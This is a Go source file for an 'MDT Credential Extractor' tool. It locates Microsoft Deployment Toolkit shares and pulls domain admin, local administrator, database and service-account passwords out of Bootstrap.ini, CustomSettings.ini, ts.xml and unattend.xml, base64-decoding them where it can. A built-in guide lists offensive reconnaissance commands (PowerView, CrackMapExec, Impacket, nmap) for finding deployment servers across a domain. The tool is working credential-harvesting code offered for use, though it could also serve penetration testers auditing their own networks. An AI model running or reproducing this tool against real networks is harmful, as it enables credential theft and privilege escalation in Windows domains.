package main

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"encoding/xml"
	"flag"
	"fmt"
	"io/ioutil"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
)

// Credential represents an extracted credential
type Credential struct {
	FilePath string
	Key      string
	Value    string
	FileType string
}

// TargetFiles defines files to search for
var TargetFiles = []string{
	"Bootstrap.ini",
	"CustomSettings.ini",
	"ts.xml",
	"unattend.xml",
}

// CredentialKeys defines keys to search for
var CredentialKeys = []string{
	// Domain Join Credentials
	"DomainAdmin",
	"DomainAdminPassword",
	"DomainAdminDomain",
	// Deployment Share Authentication
	"UserID",
	"UserPassword",
	"UserDomain",
	// Local Administrator
	"AdminPassword",
	// Database Authentication
	"DBID",
	"DBPwd",
	// Active Directory Domain Services (ADDS)
	"ADDSUserName",
	"ADDSUserDomain",
	"ADDSPassword",
	// Additional common properties
	"SQLUserID",
	"SQLUserPassword",
	"BackupUserID",
	"BackupUserPassword",
}

// Colors for output
const (
	ColorReset  = "\033[0m"
	ColorRed    = "\033[31m"
	ColorGreen  = "\033[32m"
	ColorYellow = "\033[33m"
	ColorBlue   = "\033[34m"
	ColorPurple = "\033[35m"
	ColorCyan   = "\033[36m"
	ColorWhite  = "\033[37m"
)

func main() {
	// Parse command-line arguments
	sharePath := flag.String("path", "", "Path to MDT deployment share (if not specified, auto-discover)")
	verbose := flag.Bool("v", false, "Verbose output")
	showGuide := flag.Bool("guide", false, "Show network discovery command guide")
	domain := flag.String("domain", "", "Domain name for command guide examples")
	flag.Parse()

	printBanner()

	// If guide mode is requested, show it and exit
	if *showGuide {
		showNetworkDiscoveryGuide(*domain)
		os.Exit(0)
	}

	var pathsToScan []string

	if *sharePath == "" {
		// Auto-discover MDT shares
		fmt.Println(ColorYellow + "[*] No path specified, auto-discovering MDT deployment shares..." + ColorReset)
		fmt.Println()

		discoveredPaths := discoverMDTShares(*verbose)
		if len(discoveredPaths) == 0 {
			fmt.Println(ColorRed + "[!] No MDT deployment shares found" + ColorReset)
			fmt.Println(ColorYellow + "[*] Tip: Use -path to specify a custom path" + ColorReset)
			fmt.Println(ColorYellow + "[*] Tip: Use -guide for network discovery command reference" + ColorReset)
			os.Exit(1)
		}

		fmt.Printf(ColorGreen+"[+] Found %d MDT deployment share(s):\n"+ColorReset, len(discoveredPaths))
		for i, path := range discoveredPaths {
			fmt.Printf("    %d. %s\n", i+1, path)
		}
		fmt.Println()

		pathsToScan = discoveredPaths
	} else {
		// Check if specified path exists
		if _, err := os.Stat(*sharePath); os.IsNotExist(err) {
			fmt.Printf(ColorRed+"[!] Error: Path does not exist: %s\n"+ColorReset, *sharePath)
			os.Exit(1)
		}
		pathsToScan = []string{*sharePath}
	}

	allCredentials := []Credential{}

	// Scan each discovered path
	for _, scanPath := range pathsToScan {
		fmt.Printf(ColorCyan+"[*] Scanning: %s\n"+ColorReset, scanPath)

		credentials := scanMDTShare(scanPath, *verbose)
		allCredentials = append(allCredentials, credentials...)
	}

	// Display results
	displayResults(allCredentials)
}

// scanMDTShare scans a single MDT share for credentials
func scanMDTShare(sharePath string, verbose bool) []Credential {
	credentials := []Credential{}

	// Scan for target files
	err := filepath.Walk(sharePath, func(path string, info os.FileInfo, err error) error {
		if err != nil {
			if verbose {
				fmt.Printf(ColorYellow+"[!] Warning: Cannot access %s: %v\n"+ColorReset, path, err)
			}
			return nil
		}

		if info.IsDir() {
			return nil
		}

		// Check if this is a target file
		fileName := filepath.Base(path)
		for _, targetFile := range TargetFiles {
			if strings.EqualFold(fileName, targetFile) {
				if verbose {
					fmt.Printf(ColorBlue+"[*] Found target file: %s\n"+ColorReset, path)
				}

				// Parse the file based on its type
				var creds []Credential
				if strings.HasSuffix(strings.ToLower(fileName), ".ini") {
					creds = parseINIFile(path)
				} else if strings.HasSuffix(strings.ToLower(fileName), ".xml") {
					creds = parseXMLFile(path)
				}

				credentials = append(credentials, creds...)
			}
		}

		return nil
	})

	if err != nil {
		fmt.Printf(ColorRed+"[!] Error during scan: %v\n"+ColorReset, err)
	}

	return credentials
}

// discoverMDTShares automatically discovers MDT deployment shares
func discoverMDTShares(verbose bool) []string {
	var mdtPaths []string
	foundPaths := make(map[string]bool) // To avoid duplicates

	// Method 1: Check Windows Registry (if on Windows)
	if runtime.GOOS == "windows" {
		if verbose {
			fmt.Println(ColorBlue + "[*] Checking Windows Registry..." + ColorReset)
		}
		regPaths := checkMDTRegistry(verbose)
		for _, path := range regPaths {
			if !foundPaths[path] {
				mdtPaths = append(mdtPaths, path)
				foundPaths[path] = true
			}
		}
	}

	// Method 2: Check deployment logs
	if verbose {
		fmt.Println(ColorBlue + "[*] Checking deployment logs..." + ColorReset)
	}
	logPaths := checkDeploymentLogs(verbose)
	for _, path := range logPaths {
		if !foundPaths[path] {
			mdtPaths = append(mdtPaths, path)
			foundPaths[path] = true
		}
	}

	// Method 3: Scan all drives for common MDT directory names
	if verbose {
		fmt.Println(ColorBlue + "[*] Scanning drives for MDT shares..." + ColorReset)
	}

	// Common MDT directory names
	mdtDirNames := []string{
		"DeploymentShare",
		"DeploymentShare$",
		"MDTBuildLab",
		"MDTProduction",
		"MDT",
		"Deployment",
	}

	// Get all available drives
	drives := getAvailableDrives()

	for _, drive := range drives {
		if verbose {
			fmt.Printf(ColorBlue+"[*] Checking drive: %s\n"+ColorReset, drive)
		}

		// Check each common MDT directory name
		for _, dirName := range mdtDirNames {
			testPath := filepath.Join(drive, dirName)

			// Check if path exists
			if info, err := os.Stat(testPath); err == nil && info.IsDir() {
				// Verify it's an MDT share by checking for Control folder
				controlPath := filepath.Join(testPath, "Control")
				if _, err := os.Stat(controlPath); err == nil {
					if !foundPaths[testPath] {
						if verbose {
							fmt.Printf(ColorGreen+"[+] Found MDT share: %s\n"+ColorReset, testPath)
						}
						mdtPaths = append(mdtPaths, testPath)
						foundPaths[testPath] = true
					}
				}
			}
		}
	}

	return mdtPaths
}

// checkMDTRegistry checks Windows Registry for MDT paths
func checkMDTRegistry(verbose bool) []string {
	var paths []string

	// Registry keys to check for MDT information
	regKeys := []string{
		`HKLM\Software\Microsoft\Deployment 4`,
		`HKLM\Software\Wow6432Node\Microsoft\Deployment 4`,
		`HKLM\System\CurrentControlSet\Services\WDSServer`,
		`HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall`,
	}

	for _, regKey := range regKeys {
		if verbose {
			fmt.Printf(ColorBlue+"[*] Querying registry key: %s\n"+ColorReset, regKey)
		}

		// Try to read registry using reg query command
		cmd := exec.Command("reg", "query", regKey, "/s")
		var out bytes.Buffer
		cmd.Stdout = &out
		cmd.Stderr = nil

		err := cmd.Run()
		if err != nil {
			// Key doesn't exist or no permission
			continue
		}

		output := out.String()

		// Parse output for deployment share paths
		// Look for patterns like C:\DeploymentShare or \\server\share
		pathPatterns := []*regexp.Regexp{
			regexp.MustCompile(`([A-Z]:\\[^\r\n\t]+DeploymentShare[^\s\r\n\t]*)`),
			regexp.MustCompile(`([A-Z]:\\[^\r\n\t]+MDT[^\s\r\n\t]*)`),
			regexp.MustCompile(`(\\\\[A-Za-z0-9\-_\.]+\\[A-Za-z0-9\-_$]+)`),
			regexp.MustCompile(`DeployRoot\s+REG_SZ\s+([^\r\n]+)`),
		}

		for _, pattern := range pathPatterns {
			matches := pattern.FindAllStringSubmatch(output, -1)
			for _, match := range matches {
				if len(match) > 1 {
					path := strings.TrimSpace(match[1])

					// Verify if it's a valid directory
					if _, err := os.Stat(path); err == nil {
						// Check if it's an MDT share
						controlPath := filepath.Join(path, "Control")
						if _, err := os.Stat(controlPath); err == nil {
							if verbose {
								fmt.Printf(ColorGreen+"[+] Found MDT path in registry: %s\n"+ColorReset, path)
							}
							paths = append(paths, path)
						}
					}
				}
			}
		}
	}

	return paths
}

// checkDeploymentLogs checks deployment log files for MDT share paths
func checkDeploymentLogs(verbose bool) []string {
	var paths []string

	// Check common log locations
	logPaths := []string{
		filepath.Join(os.Getenv("WINDIR"), "TEMP", "DeploymentLogs"),
		filepath.Join(os.Getenv("TEMP"), "DeploymentLogs"),
		"C:\\MININT\\SMSOSD\\OSDLOGS",
		"C:\\_SMSTaskSequence\\Logs",
	}

	// Common MDT log files
	logFiles := []string{
		"BDD.log",
		"ZTIGather.log",
		"ZTIDrivers.log",
	}

	for _, logPath := range logPaths {
		if _, err := os.Stat(logPath); err == nil {
			if verbose {
				fmt.Printf(ColorBlue+"[*] Checking log directory: %s\n"+ColorReset, logPath)
			}

			// Check each log file
			for _, logFile := range logFiles {
				logFilePath := filepath.Join(logPath, logFile)
				if _, err := os.Stat(logFilePath); err == nil {
					if verbose {
						fmt.Printf(ColorBlue+"[*] Parsing log file: %s\n"+ColorReset, logFilePath)
					}

					// Parse log file for DeployRoot paths
					foundPaths := parseLogForDeployRoot(logFilePath, verbose)
					paths = append(paths, foundPaths...)
				}
			}
		}
	}

	return paths
}

// parseLogForDeployRoot parses MDT log files for DeployRoot paths
func parseLogForDeployRoot(logFilePath string, verbose bool) []string {
	var paths []string
	foundPaths := make(map[string]bool)

	file, err := os.Open(logFilePath)
	if err != nil {
		return paths
	}
	defer file.Close()

	// Regular expressions to match deployment share paths
	// Examples: \\SERVER\DeploymentShare$, \\MDT-SERVER\Share
	patterns := []*regexp.Regexp{
		regexp.MustCompile(`DeployRoot[=\s]+([\\]{2}[^\s\r\n]+)`),
		regexp.MustCompile(`\\\\([A-Za-z0-9\-_]+)\\([A-Za-z0-9\-_$]+)`),
		regexp.MustCompile(`([A-Z]:\\[^:\r\n\t]+DeploymentShare[^\s\r\n\t]*)`),
	}

	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := scanner.Text()

		for _, pattern := range patterns {
			matches := pattern.FindStringSubmatch(line)
			if len(matches) > 1 {
				path := matches[1]

				// If it's a UNC path, try to convert to local path
				// For now, just store the path
				if !foundPaths[path] {
					if verbose {
						fmt.Printf(ColorGreen+"[+] Found path in log: %s\n"+ColorReset, path)
					}
					// Note: UNC paths like \\server\share need to be accessible
					// We'll just record them for now
					foundPaths[path] = true
					paths = append(paths, path)
				}
			}
		}
	}

	return paths
}

// getAvailableDrives returns all available drive letters on Windows
func getAvailableDrives() []string {
	var drives []string

	// On Windows, check drives from A: to Z:
	for drive := 'A'; drive <= 'Z'; drive++ {
		drivePath := string(drive) + ":\\"

		// Check if drive exists
		if _, err := os.Stat(drivePath); err == nil {
			drives = append(drives, drivePath)
		}
	}

	// If no drives found (likely on Linux/Mac for testing), use current directory
	if len(drives) == 0 {
		drives = append(drives, ".")
	}

	return drives
}

// showNetworkDiscoveryGuide displays a comprehensive guide for MDT network discovery
func showNetworkDiscoveryGuide(domain string) {
	fmt.Println()
	fmt.Println(ColorPurple + "╔══════════════════════════════════════════════════════════════╗" + ColorReset)
	fmt.Println(ColorPurple + "║         MDT Network Discovery - Command Reference            ║" + ColorReset)
	fmt.Println(ColorPurple + "╚══════════════════════════════════════════════════════════════╝" + ColorReset)
	fmt.Println()
	fmt.Println(ColorYellow + "[i] This guide provides commands for discovering MDT servers on the network" + ColorReset)
	fmt.Println(ColorYellow + "[i] Some commands require elevated privileges or specific tools" + ColorReset)
	fmt.Println(ColorYellow + "[i] Once you find a server, use: mdtcred.exe -path \\\\server\\share$" + ColorReset)
	fmt.Println()

	// Method 1: LDAP Query for intellimirrorSCP
	fmt.Println(ColorGreen + "═══ Method 1: LDAP Query for intellimirrorSCP ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] Using ldeep (External Python tool - pip install ldeep):" + ColorReset)
	if domain != "" {
		fmt.Printf("    ldeep ldap -u <user> -p <pass> -d %s -s ldap://<dc> search '(objectclass=intellimirrorSCP)'\n", domain)
	} else {
		fmt.Println("    ldeep ldap -u <user> -p <pass> -d <domain> -s ldap://<dc> search '(objectclass=intellimirrorSCP)'")
	}
	fmt.Println()
	fmt.Println(ColorCyan + "[*] Using PowerShell (Requires ActiveDirectory module - RSAT):" + ColorReset)
	fmt.Println("    Import-Module ActiveDirectory  # Install via RSAT or 'Install-WindowsFeature RSAT-AD-PowerShell'")
	fmt.Println("    Get-ADObject -Filter 'objectClass -eq \"intellimirrorSCP\"' -Properties *")
	fmt.Println("    Get-ADObject -LDAPFilter '(objectclass=intellimirrorSCP)' -Properties *")
	fmt.Println()

	// Method 2: SMB Share Enumeration
	fmt.Println(ColorGreen + "═══ Method 2: SMB Share Enumeration ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] Windows Native Commands (Built-in):" + ColorReset)
	fmt.Println("    net view \\\\<server> /all")
	fmt.Println("    net view /domain")
	fmt.Println("    net view /domain:<domain_name>")
	fmt.Println()
	fmt.Println(ColorCyan + "[*] PowerShell Built-in (No module required):" + ColorReset)
	fmt.Println("    Get-SmbShare -CimSession <server>  # Windows 8/Server 2012+")
	fmt.Println("    Get-WmiObject -Class Win32_Share -ComputerName <server>  # All Windows versions")
	fmt.Println()
	fmt.Println(ColorCyan + "[*] PowerView (Requires PowerView.ps1 - https://github.com/PowerShellMafia/PowerSploit):" + ColorReset)
	fmt.Println("    Import-Module .\\PowerView.ps1")
	fmt.Println("    Invoke-ShareFinder -Domain <domain>")
	fmt.Println()
	fmt.Println(ColorCyan + "[*] Using Impacket (External Python tool - pip install impacket):" + ColorReset)
	fmt.Println("    smbclient.py <domain>/<user>:<pass>@<server> -k")
	fmt.Println()
	fmt.Println(ColorYellow + "[i] Common MDT shares: REMINST, DeploymentShare$, MDTProduction$, MDTBuildLab$, Logs$" + ColorReset)
	fmt.Println()

	// Method 3: Find Domain Computers
	fmt.Println(ColorGreen + "═══ Method 3: Enumerate Domain Computers ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] PowerShell (Requires ActiveDirectory module - RSAT):" + ColorReset)
	fmt.Println("    Import-Module ActiveDirectory")
	fmt.Println("    Get-ADComputer -Filter * -Properties OperatingSystem | Where {$_.OperatingSystem -like '*Server*'}")
	fmt.Println("    Get-ADComputer -Filter 'Name -like \"*MDT*\" -or Name -like \"*WDS*\"'")
	fmt.Println()
	fmt.Println(ColorCyan + "[*] PowerView (Requires PowerView.ps1):" + ColorReset)
	fmt.Println("    Import-Module .\\PowerView.ps1")
	fmt.Println("    Get-DomainComputer -Properties dnshostname | Where {$_.dnshostname -like '*mdt*'}")
	fmt.Println("    Find-DomainShare -CheckShareAccess")
	fmt.Println()

	// Method 4: Check for WDS/MDT Services
	fmt.Println(ColorGreen + "═══ Method 4: Service and Port Scanning ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] Nmap (External tool - https://nmap.org):" + ColorReset)
	fmt.Println("    nmap -p 5040 -sV <subnet>")
	fmt.Println("    nmap -p 67,69,4011,5040 -sV <subnet>  # DHCP, TFTP, PXE, WDS")
	fmt.Println()
	fmt.Println(ColorCyan + "[*] PowerShell Built-in (Windows 8/Server 2012+):" + ColorReset)
	fmt.Println("    Test-NetConnection -ComputerName <server> -Port 5040")
	fmt.Println()
	fmt.Println(ColorCyan + "[*] Impacket (External Python tool):" + ColorReset)
	fmt.Println("    rpcdump.py <domain>/<user>:<pass>@<target>")
	fmt.Println()

	// Method 5: Query DNS
	fmt.Println(ColorGreen + "═══ Method 5: DNS Queries ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] PowerShell Built-in:" + ColorReset)
	fmt.Println("    Resolve-DnsName -Name wds -Type A")
	fmt.Println("    Resolve-DnsName -Name mdt -Type A")
	fmt.Println()
	fmt.Println(ColorCyan + "[*] Windows Command (Built-in):" + ColorReset)
	fmt.Println("    nslookup wds")
	fmt.Println("    nslookup mdt")
	fmt.Println()

	// Method 6: Check Registry on Deployed Machines
	fmt.Println(ColorGreen + "═══ Method 6: Check Deployed Machine Registry ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] PowerShell Built-in:" + ColorReset)
	fmt.Println("    Get-ItemProperty -Path 'HKLM:\\Software\\Microsoft\\Deployment 4'")
	fmt.Println()
	fmt.Println(ColorCyan + "[*] Windows Command (Built-in):" + ColorReset)
	fmt.Println("    reg query \"HKLM\\Software\\Microsoft\\Deployment 4\" /s")
	fmt.Println()

	// Method 7: Search Deployment Logs
	fmt.Println(ColorGreen + "═══ Method 7: Search Deployment Logs ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] PowerShell Built-in:" + ColorReset)
	fmt.Println("    Get-ChildItem C:\\Windows\\Temp\\DeploymentLogs -Recurse -Filter *.log | Select-String 'DeployRoot'")
	fmt.Println("    Get-ChildItem C:\\MININT\\SMSOSD\\OSDLOGS -Recurse -Filter *.log | Select-String 'DeployRoot'")
	fmt.Println()

	// Method 8: PowerShell Scripts
	fmt.Println(ColorGreen + "═══ Method 8: PowerShell Scripts ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] Custom PowerShell script (Requires ActiveDirectory module):" + ColorReset)
	fmt.Println(`    Import-Module ActiveDirectory`)
	fmt.Println(`    $servers = Get-ADComputer -Filter * -Properties Name`)
	fmt.Println(`    foreach ($server in $servers) {`)
	fmt.Println(`        $shares = net view \\$($server.Name) 2>$null | Select-String 'Deployment|MDT|REMINST'`)
	fmt.Println(`        if ($shares) { Write-Host "Found on: $($server.Name)" }`)
	fmt.Println(`    }`)
	fmt.Println()

	// Method 9: Using CrackMapExec
	fmt.Println(ColorGreen + "═══ Method 9: CrackMapExec ═══" + ColorReset)
	fmt.Println(ColorCyan + "[*] CrackMapExec (External tool - pip install crackmapexec):" + ColorReset)
	fmt.Println("    crackmapexec smb <subnet> -u <user> -p <pass> --shares")
	fmt.Println("    crackmapexec smb <subnet> -u <user> -p <pass> -M spider_plus")
	fmt.Println()

	// Additional Tips
	fmt.Println(ColorGreen + "═══ Additional Tips ═══" + ColorReset)
	fmt.Println(ColorYellow + "[i] Look for MDT-related service accounts:" + ColorReset)
	fmt.Println("    - MDT_BA (Build Account)")
	fmt.Println("    - MDT_JD (Join Domain Account)")
	fmt.Println("    - svc_mdt, mdt_admin, etc.")
	fmt.Println()
	fmt.Println(ColorYellow + "[i] Common MDT server naming patterns:" + ColorReset)
	fmt.Println("    - MDT, MDT-SERVER, WDS, DEPLOYMENT, BUILD, etc.")
	fmt.Println()

	fmt.Println(ColorPurple + "════════════════════════════════════════════════════════════════" + ColorReset)
	fmt.Println()
	fmt.Println(ColorGreen + "[*] After discovering MDT servers, extract credentials with:" + ColorReset)
	fmt.Println(ColorCyan + "    mdtcred.exe -path <discovered_path>" + ColorReset)
	fmt.Println(ColorCyan + "    mdtcred.exe -path \\\\server\\DeploymentShare$ -v" + ColorReset)
	fmt.Println()
}

// displayResults displays the extracted credentials
func displayResults(credentials []Credential) {
	fmt.Println()
	fmt.Println(ColorGreen + "==================== RESULTS ====================" + ColorReset)
	fmt.Println()

	if len(credentials) == 0 {
		fmt.Println(ColorYellow + "[*] No credentials found" + ColorReset)
	} else {
		fmt.Printf(ColorGreen+"[+] Found %d credential(s):\n\n"+ColorReset, len(credentials))

		lastFile := ""
		for _, cred := range credentials {
			if cred.FilePath != lastFile {
				fmt.Printf(ColorCyan+"\nFile: %s\n"+ColorReset, cred.FilePath)
				lastFile = cred.FilePath
			}
			fmt.Printf("  %s%-25s%s = %s%s%s\n",
				ColorYellow, cred.Key, ColorReset,
				ColorGreen, cred.Value, ColorReset)
		}
	}

	fmt.Println()
	fmt.Println(ColorGreen + "=================================================" + ColorReset)
}

func printBanner() {
	banner := `
 __  __ ____ _____  ____              _
|  \/  |  _ \_   _|/ ___|_ __ ___  __| |
| |\/| | | | || | | |   | '__/ _ \/ _` + "`" + ` |
| |  | | |_| || | | |___| | |  __/ (_| |
|_|  |_|____/ |_|  \____|_|  \___|\__,_|

MDT Credential Extractor v1.0
By Security Researcher - Based on TrustedSec Research
`
	fmt.Println(ColorPurple + banner + ColorReset)
}

// parseINIFile extracts credentials from INI files
func parseINIFile(filePath string) []Credential {
	credentials := []Credential{}

	file, err := os.Open(filePath)
	if err != nil {
		return credentials
	}
	defer file.Close()

	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())

		// Skip comments and empty lines
		if line == "" || strings.HasPrefix(line, ";") || strings.HasPrefix(line, "#") {
			continue
		}

		// Parse key=value pairs
		if strings.Contains(line, "=") {
			parts := strings.SplitN(line, "=", 2)
			if len(parts) == 2 {
				key := strings.TrimSpace(parts[0])
				value := strings.TrimSpace(parts[1])

				// Check if this is a credential key
				for _, credKey := range CredentialKeys {
					if strings.EqualFold(key, credKey) && value != "" {
						credentials = append(credentials, Credential{
							FilePath: filePath,
							Key:      key,
							Value:    value,
							FileType: "INI",
						})
					}
				}
			}
		}
	}

	return credentials
}

// parseXMLFile extracts credentials from XML files
func parseXMLFile(filePath string) []Credential {
	credentials := []Credential{}

	content, err := ioutil.ReadFile(filePath)
	if err != nil {
		return credentials
	}

	// Parse XML to find credential values
	// We'll search for credential keys in XML content
	contentStr := string(content)

	// Check for unattend.xml format
	if strings.Contains(strings.ToLower(filePath), "unattend") {
		creds := parseUnattendXML(content, filePath)
		credentials = append(credentials, creds...)
	}

	// Check for ts.xml format (Task Sequence)
	if strings.Contains(strings.ToLower(filePath), "ts.xml") {
		creds := parseTSXML(content, filePath)
		credentials = append(credentials, creds...)
	}

	// Generic XML parsing - search for credential keys in text content
	for _, credKey := range CredentialKeys {
		// Search for patterns like <Key>Value</Key> or key="value"
		searchPatterns := []string{
			fmt.Sprintf("<%s>", credKey),
			fmt.Sprintf(`%s="`, credKey),
			fmt.Sprintf(`%s='`, credKey),
		}

		for _, pattern := range searchPatterns {
			if strings.Contains(contentStr, pattern) {
				// Extract the value
				value := extractXMLValue(contentStr, credKey)
				if value != "" {
					credentials = append(credentials, Credential{
						FilePath: filePath,
						Key:      credKey,
						Value:    value,
						FileType: "XML",
					})
				}
			}
		}
	}

	return credentials
}

// extractXMLValue extracts value from XML content
func extractXMLValue(content, key string) string {
	// Try tag format: <Key>Value</Key>
	startTag := fmt.Sprintf("<%s>", key)
	endTag := fmt.Sprintf("</%s>", key)

	startIdx := strings.Index(content, startTag)
	if startIdx != -1 {
		startIdx += len(startTag)
		endIdx := strings.Index(content[startIdx:], endTag)
		if endIdx != -1 {
			return strings.TrimSpace(content[startIdx : startIdx+endIdx])
		}
	}

	// Try attribute format: key="value"
	attrPattern := fmt.Sprintf(`%s="`, key)
	startIdx = strings.Index(content, attrPattern)
	if startIdx != -1 {
		startIdx += len(attrPattern)
		endIdx := strings.Index(content[startIdx:], `"`)
		if endIdx != -1 {
			return strings.TrimSpace(content[startIdx : startIdx+endIdx])
		}
	}

	return ""
}

// decodePassword attempts to decode a password that might be base64 encoded
func decodePassword(password string) string {
	// First, try to decode from base64
	decoded, err := base64.StdEncoding.DecodeString(password)
	if err == nil {
		// Check if decoded string is printable
		decodedStr := string(decoded)
		if isPrintable(decodedStr) {
			return decodedStr
		}
	}

	// Return original if not base64 or not printable
	return password
}

// isPrintable checks if a string contains only printable characters
func isPrintable(s string) bool {
	for _, r := range s {
		if r < 32 || r > 126 {
			return false
		}
	}
	return len(s) > 0
}

// parseUnattendXML parses unattend.xml files
func parseUnattendXML(content []byte, filePath string) []Credential {
	credentials := []Credential{}

	type Password struct {
		Value     string `xml:"Value"`
		PlainText string `xml:"PlainText"`
	}

	type AutoLogon struct {
		Password Password `xml:"Password"`
		Username string   `xml:"Username"`
		Domain   string   `xml:"Domain"`
	}

	type UserAccounts struct {
		AdministratorPassword Password `xml:"AdministratorPassword"`
	}

	// Try to parse AutoLogon
	var autoLogon AutoLogon
	if err := xml.Unmarshal(content, &autoLogon); err == nil {
		if autoLogon.Username != "" {
			credentials = append(credentials, Credential{
				FilePath: filePath,
				Key:      "AutoLogon.Username",
				Value:    autoLogon.Username,
				FileType: "XML",
			})
		}
		if autoLogon.Password.Value != "" {
			// Decode password if it's base64 encoded
			password := autoLogon.Password.Value
			if strings.ToLower(autoLogon.Password.PlainText) != "true" {
				password = decodePassword(password)
			}

			credentials = append(credentials, Credential{
				FilePath: filePath,
				Key:      "AutoLogon.Password",
				Value:    password,
				FileType: "XML",
			})
		}
		if autoLogon.Domain != "" {
			credentials = append(credentials, Credential{
				FilePath: filePath,
				Key:      "AutoLogon.Domain",
				Value:    autoLogon.Domain,
				FileType: "XML",
			})
		}
	}

	// Try to parse AdministratorPassword
	var userAccounts UserAccounts
	if err := xml.Unmarshal(content, &userAccounts); err == nil {
		if userAccounts.AdministratorPassword.Value != "" {
			password := userAccounts.AdministratorPassword.Value
			if strings.ToLower(userAccounts.AdministratorPassword.PlainText) != "true" {
				password = decodePassword(password)
			}

			credentials = append(credentials, Credential{
				FilePath: filePath,
				Key:      "AdministratorPassword",
				Value:    password,
				FileType: "XML",
			})
		}
	}

	return credentials
}

// parseTSXML parses ts.xml (Task Sequence) files
func parseTSXML(content []byte, filePath string) []Credential {
	credentials := []Credential{}

	// Task sequence XML contains variables and settings
	contentStr := string(content)

	// Common Task Sequence credential variables
	tsVariables := []string{
		// OSD (Operating System Deployment) Variables
		"OSDJOINACCOUNT",
		"OSDJOINPASSWORD",
		// Standard MDT Variables
		"DomainAdmin",
		"DomainAdminPassword",
		"UserID",
		"UserPassword",
		"AdminPassword",
		// ADDS Variables
		"ADDSUserName",
		"ADDSPassword",
	}

	// Search for Task Sequence variables in XML
	for _, varName := range tsVariables {
		value := extractTSVariable(contentStr, varName)
		if value != "" {
			// Try to decode if it's base64
			decodedValue := decodePassword(value)
			credentials = append(credentials, Credential{
				FilePath: filePath,
				Key:      varName,
				Value:    decodedValue,
				FileType: "XML",
			})
		}
	}

	return credentials
}

// extractTSVariable extracts Task Sequence variable values from XML
func extractTSVariable(content, varName string) string {
	// Look for variable declarations in Task Sequence XML
	// Common patterns:
	// <variable name="VarName" property="Value">encoded_value</variable>
	// <variable name="VarName">value</variable>

	// Pattern 1: Look for variable tags with name attribute
	if idx := strings.Index(content, fmt.Sprintf(`name="%s"`, varName)); idx != -1 {
		// Find the closing tag
		start := strings.Index(content[idx:], ">")
		if start != -1 {
			start = idx + start + 1
			end := strings.Index(content[start:], "</variable>")
			if end != -1 {
				value := strings.TrimSpace(content[start : start+end])
				if value != "" {
					return value
				}
			}
		}
	}

	// Pattern 2: Generic XML tag with variable name
	value := extractXMLValue(content, varName)
	if value != "" {
		return value
	}

	return ""
}
